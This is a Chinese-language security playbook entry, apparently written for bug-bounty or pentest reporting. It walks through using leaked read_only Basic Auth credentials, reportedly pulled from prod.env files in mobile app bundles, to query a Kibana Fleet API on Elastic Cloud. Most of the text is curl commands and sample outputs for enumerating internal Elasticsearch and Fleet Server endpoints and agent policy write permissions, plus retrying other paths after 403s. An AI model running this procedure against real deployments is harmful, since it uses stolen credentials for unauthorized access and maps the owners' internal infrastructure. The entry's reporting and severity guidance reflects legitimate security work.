# Kibana read_only 凭据读 Fleet 管理 API（内部端点 + 策略结构泄露）

> 形态：Elastic Cloud 托管栈，两个端点并存 ——
> ES `https://<deployment>.es.<region>.aws.found.io:9243` 与
> Kibana `https://<deployment>.kb.es.<region>.aws.found.io:9243`。
> 本条只讲 **Kibana 侧 Fleet 管理 API**。ES 侧（凭据有效性判定 / _search 读文档）
> 见 kb `elastic-cloud-leaked-basic-auth-validate-read-only-doc-read`（id 1556）。
> 脱敏：口令、base64、32 位 hex deployment id 一律写作 `<REDACTED>` / `<DEPLOY_ID>`。

## 0. 为什么 403 之后还有东西可读

同一个账号在 Elastic Cloud 里有**两套授权面**：

- ES 侧：`read_only` 角色 → `_cat/*`、`_cluster/*`、`_mapping` 全 403，仅 `_search` 200；
- Kibana 侧：Kibana privileges 由平台/管理员单独发，常见是把账号映射到
  `viewer` 一类角色，但**Fleet 的 `read` 权限仍会随基础空间权限带出**。

于是「ES 元数据全封」不等于「Kibana 管理 API 也封」。Fleet 是独立的应用层 API，
走 Kibana 的 `/api/fleet/*`，命中与否取决于 Kibana privileges 而不是 ES roles。

**判据**：Kibana 的 403 响应体里会点出缺失的是哪个 privilege，例如
`granted by the Kibana privileges [fleet-agents-all,fleet-setup]` —— 这行字本身就是
权限边界说明书，把它抄进报告。

## 1. 前置

- Basic Auth 凭据：`<user>.<env>:<REDACTED>`（典型来源：IPA/APK 的
  `flutter_assets/assets/env/prod.env`，键名如 `*_ANALYSIS_AUTH`、`ELASTICPRESS_*`，
  值为 base64 的 `user:pass`；口令可能含 `#`，shell 用单引号包裹）。
- 从 env 里的主机名推出 Kibana 端点：`<deployment>.kb.es.<region>.aws.found.io:9243`
  （**https**；`kb.` 段是 Kibana，`es.` 段是 Elasticsearch，别打错）。
- 本机有系统代理 / fake-ip 时一律 `curl --noproxy '*'`（该 host 常过不了平台代理，
  TLS 直接不通；代理错误页还会造出假 200）。

## 2. 步骤一：定版（确认是 Kibana 而不是 ES）

```bash
KB='<deployment>.kb.es.<region>.aws.found.io:9243'
U='<user>.<env>:<REDACTED>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64)'

curl -sS -k --noproxy '*' -A "$UA" -u "$U" \
  -o status.json -w '%{http_code} %{size_download}\n' \
  "https://$KB/api/status"
```

实测回显（200）：

```json
{"name":"<instance-name>","uuid":"<uuid>",
 "version":{"number":"9.2.4","build_number":...},
 "status":{"overall":{"level":"available"}}}
```

判据：`version.number` 出现在 9.x 才继续（7.10 起 Fleet 管理 API 才齐全）。
若返回 `security_exception / missing authentication credentials`，说明打到了 ES 端口或缺少 Basic 头。

## 3. 步骤二：Fleet outputs —— 泄露内部 Elasticsearch 输出端

```bash
curl -sS -k --noproxy '*' -A "$UA" -u "$U" -H 'kbn-xsrf: true' \
  -o outputs.json -w '%{http_code} %{size_download}\n' \
  "https://$KB/api/fleet/outputs"
```

实测回显（200）：

```json
{"items":[
  {"id":"fleet-default-output","name":"default","type":"elasticsearch","is_default":true,
   "hosts":["https://<DEPLOY_ID>.us-east-1.aws.found.io:443"]},
  {"id":"es-agentless-output","type":"elasticsearch",
   "hosts":["https://<DEPLOY_ID>.us-east-1.aws.found.io:443"]}],
 "total":2}
```

要点：
- `hosts[]` 是**内部**输出端地址（不含凭据），直接把内网/云内拓扑送到手上；
- `service_token` 字段是**被省略**而不是被遮蔽 —— 报告里别写成"token 已脱敏"；
- 有 `es-agentless-output` 一类条目，说明该 deployment 还挂了 agentless 集成面，可作下一步测绘对象。

## 4. 步骤三：Fleet Server 内部端点

```bash
curl -sS -k --noproxy '*' -A "$UA" -u "$U" \
  -o fsh.json -w '%{http_code} %{size_download}\n' \
  "https://$KB/api/fleet/fleet_server_hosts"
```

实测回显（200）：

```json
{"items":[{"id":"fleet-default-fleet-server-host","is_default":true,
  "host_urls":["https://<DEPLOY_ID>.fleet.<region>.aws.found.io:443"]}], ...}
```

`host_urls[]` 即 agent 回连的 Fleet Server 地址，配合第 3 步的 ES 输出端，
就能把该租户的 agent 数据管道两端都画出来。

## 5. 步骤四：编译后的 agent policy（结构 + 写权限清单）

```bash
# 先列策略拿 id
curl -sS -k --noproxy '*' -A "$UA" -u "$U" \
  "https://$KB/api/fleet/agent_policies?perPage=100" -o policies.json

# 再取某条策略的完整编译体
curl -sS -k --noproxy '*' -A "$UA" -u "$U" \
  -o policy_full.json -w '%{http_code} %{size_download}\n' \
  "https://$KB/api/fleet/agent_policies/<POLICY_ID>/full"
```

实测回显（200）关键结构：

```json
{"item":{
  "id":"<POLICY_ID>","name":"...","namespace":"default",
  "inputs":[{"type":"...","policy":{"...":...}}],
  "output_permissions":{"default":{
      "inputs":[...],
      "privileges":["auto_configure","create_doc"]}},
  "signed":{"data":"eyJ...","signature":"..."},
  "secret_references":[]}}
```

可提取的情报：
- `output_permissions.*.privileges`：agent 对哪些 data stream 有 `create_doc`（写）权限 ——
  这是「哪些索引之后可能被写入/投毒」的清单，属测绘价值而非利用；
- `signed.data` 是 JWT 形式的签名策略体，`secret_references: []` 表示没有内联密钥；
- `inputs` 给出该租户接入了哪些集成（system/logs、nginx、自定义等），可反推服务器角色。

## 6. 阴性对照：划清「只读泄露」与「管理权」

```bash
# 1) enrollment API key 面（注册新 agent 需要它）
curl -sS -k --noproxy '*' -A "$UA" -u "$U" \
  "https://$KB/api/fleet/enrollment_api_keys" -o ek.json -w '%{http_code}\n'
# 实测 403:
# {"message":"API [GET /api/fleet/enrollment_api_keys] is unauthorized for user, this action is granted by the Kibana privileges [fleet-agents-all,fleet-setup]"}

# 2) ES 侧 Fleet 内部索引
curl -sS -k --noproxy '*' -u "$U" -X POST "https://$ES_HOST:9243/.fleet-policies/_search" \
  -H 'Content-Type: application/json' -d '{"size":0}' -o es_fleet.json -w '%{http_code}\n'
# 实测 403: {"error":{"type":"security_exception","reason":"action [indices:data/read/search] is unauthorized for user ... restricted indices"}}
```

结论模板：
> 仅取得 read_only 凭据，可读 Fleet 配置面（内部 ES/Fleet Server 端点、策略结构、agent 写权限清单），
> enrollment keys 与 service tokens 均 403，未获得可写或管理级能力。

## 7. 判据速查 / 失败原因

| 现象 | 结论 / 处置 |
|---|---|
| `/api/status` 200 且 version.number=9.x | Kibana 可达，继续 |
| `/api/status` 401 `missing authentication credentials` | 漏了 `-u`，或打到了 `es.` 端点 |
| `/api/fleet/*` 200 但 body 含 `items:[]` | 有权限但 deployment 未配 Fleet（空面），不是失败 |
| `/api/fleet/*` 403 `granted by the Kibana privileges [...]` | 该 privilege 未授予；把 privilege 名抄进报告，换其他 `/api/fleet/*` 子路径再试 |
| `/api/fleet/outputs` 403，但 `/api/status` 200 | 账号只有 base 权限，Fleet 读面专属；到此为止 |
| 疑似 200 但正文是 HTML/代理错误页 | 没加 `--noproxy '*'` → 假阳性 |
| TLS reset / 超时 | 走了代理或用了 http；该 host 需直连、必须 https |
| 口令含 `#` 导致 401 | 单引号包裹，或改 `-H "Authorization: Basic <b64>"` |

## 8. 定级

- low：泄露的是部署拓扑与策略结构，未含明文密钥（`secret_references: []`、
  `service_token` 被省略）、未取得 enrollment key / service token；
- 若上一步 403 变成 200（拿到了 enrollment key 或 service token），
  就地升级为 high——那等于能注册 agent 进集群；
- 报告只写端点形态与策略结构（policy 名、集成类型、privilege 列表），
  不贴完整 signed.data，不回传任何凭据。